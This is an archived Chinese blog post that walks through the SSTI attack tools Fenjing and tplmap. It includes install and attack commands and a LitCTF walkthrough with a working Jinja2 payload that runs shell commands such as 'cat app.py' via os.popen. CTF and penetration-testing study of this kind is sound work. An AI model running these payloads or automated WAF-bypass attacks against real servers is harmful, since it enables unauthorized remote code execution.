---
title: SSTI工具
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/07/13/SSTI%E8%87%AA%E5%8A%A8%E5%B7%A5%E5%85%B7
published_at: '2024-07-12'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 'SSTI常规题通杀工具，非常好用 焚靖(fenjing)下载地址Marven11/Fenjing: 专为CTF设计的Jinja2 SSTI全自动绕WAF脚本 ) 焚靖是一个针对CTF赛事中常规Jinja SSTI题目开发的WAF检测与绕过工具。
  焚靖融合了CTF赛事中常见的SSTI绕过技巧，可以灵活组合使用各类绕过技巧...'
license: 版权归原作者所有
content_hash: sha256:e664ed860bdae0a73a78261bf63a9acc256afc138cac3a546bf8af6099fa89d1
---

> **原文标题**：SSTI工具
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/07/13/SSTI%E8%87%AA%E5%8A%A8%E5%B7%A5%E5%85%B7>
> **发布日期**：2024-07-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

SSTI常规题通杀工具，非常好用

## 焚靖(fenjing)

下载地址[Marven11/Fenjing: 专为CTF设计的Jinja2 SSTI全自动绕WAF脚本 )](https://github.com/Marven11/Fenjing)

焚靖是一个针对CTF赛事中常规Jinja SSTI题目开发的WAF检测与绕过工具。

焚靖融合了CTF赛事中常见的SSTI绕过技巧，可以灵活组合使用各类绕过技巧全自动构建payload绕过WAF.

焚靖既可以作为命令行程序使用，也可以作为python库导入到脚本中，其还提供一个网页UI方便不熟悉命令行的选手使用。

### Fenjing的安装运行：

使用pip进行安装运行：

```python
pip install fenjing
python -m fenjing webui
# python -m fenjing scan --url 'http://xxxx:xxx'
```

下载并运行docker镜像：

```bash
docker run --net host -it marven11/fenjing webui
```

使用pipx安装运行(作者推荐)：

```python
# 首先使用apt/dnf/pip/...安装pipx
#pip install pipx
# 然后用pipx自动创建独立的虚拟环境并进行安装
pipx install fenjing
fenjing webui
# fenjing scan --url 'http://xxxx:xxx'
```

### 使用：

#### webui

可以直接在webui里指定参数并自动攻击

在左边填入并点击开始分析，然后在右边输入命令即可

#### scan

在终端可以用scan功能，猜测某个页面的参数并自动攻击：

`python -m fenjing scan --url 'http://xxxx:xxx/yyy'`

#### crack

也可以用crack功能，手动指定参数进行攻击：

`python -m fenjing crack --url 'http://xxxx:xxx/yyy' --detect-mode fast --inputs aaa,bbb --method GET`

这里提供了aaa和bbb两个参数进行攻击，并使用`--detect-mode fast`加速攻击速度

#### crack-request

还可以将HTTP请求写进一个文本文件里（比如说`req.txt`）然后进行攻击

文本文件内容如下：

```http
GET /?name=PAYLOAD HTTP/1.1
Host: 127.0.0.1:5000
Connection: close
```

命令如下：

`python -m fenjing crack-request -f req.txt --host '127.0.0.1' --port 5000`

### 实例：

### [LitCTF 2024]一个….池子？ -[NSS](https://www.nssctf.cn/problem/5606)

![](./images/01.webp)

![](./images/02.webp)

输入`{{7*9}}`得到63说明存在ssti漏洞

因为主要测试fenjing所以直接给出原payload

```python
{{cycler.next.__globals__.__builtins__.__import__('os').popen('ca''t app.py').read()}}
```

用fenjing爆破

kali打开fenjing执行

```shell
python -m fenjing scan --url 'http://node4.anna.nssctf.cn:28489/'
```

![](./images/03.webp)

启动爆破

![](./images/04.webp)

成功

![](./images/05.webp)

这样我们就能执行命令，示例给了ls /

执行

![](./images/06.webp)

我们可以看到爆破的payload就是我们之前给的那个

并且我们得到根目录的文件

![](./images/07.webp)

发现flag，直接cat得到flag

![](./images/08.webp)

可以说是非常方便了

但是焚靖是一个针对CTF赛事中常规Jinja SSTI题目开发的WAF检测与绕过工具。

他针对的模板只有jinja2

除了fenjing外还有一个ssti工具：[tplmap](https://github.com/epinna/tplmap)

### Tplmap：

Tplmap 通过多种沙盒逃逸技术帮助利用代码注入和服务器端模板注入漏洞来访问底层操作系统。

该工具及其测试套件旨在研究 SSTI 漏洞类，并在 Web 应用程序渗透测试期间用作进攻性安全工具。

plmap 支持超过 15 个模板引擎、非沙盒模板引擎和类似 *eval（）* 的通用注入。

此工具我并没有使用过。

安装可参考[SSTI注入神器tplmap安装教程-CSDN博客](https://blog.csdn.net/u011250160/article/details/122023910)

使用[tplmap的安装和简单使用 - KittySmith - 博客园 (cnblogs.com)](https://www.cnblogs.com/ktsm/p/15473100.html)
